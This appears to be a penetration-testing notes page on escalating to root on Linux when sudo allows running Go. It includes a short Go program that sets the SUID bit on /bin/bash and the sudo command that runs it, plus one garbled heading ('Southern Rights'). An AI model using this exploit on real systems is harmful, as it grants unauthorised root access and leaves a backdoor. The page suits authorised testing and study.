---
title: "Sudo Go Abuse | Linux Privilege Escalation"
description: >-
  Sudo (Go) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo Go

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (Go)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
**Search for Southern Rights:**

```bash
sudo -l
```

Ability to run Go as root:

<figure><img src="../../.gitbook/assets/image (1755).png" alt=""><figcaption></figcaption></figure>

**Create root.go file:**

* Move to the system directory `/tmp` and create a `root.go` file with the following content code:

```go
package main

import (
    "log"
    "os/exec"
)

func main() {
	cmd := exec.Command("chmod", "u+s", "/bin/bash")

	err := cmd.Run()
	
	if err != nil {
		log.Fatal(err)
	}
}
```

** Implementation of root.go file with Go:**

* Using Go to run the `root.go` file, which changes the permissions of `/bin/bash` to allow any user to run it with root user privileges.

```bash
sudo /usr/local/go/bin/go run root.go
```

<figure><img src="../../.gitbook/assets/image (1756).png" alt=""><figcaption></figcaption></figure>
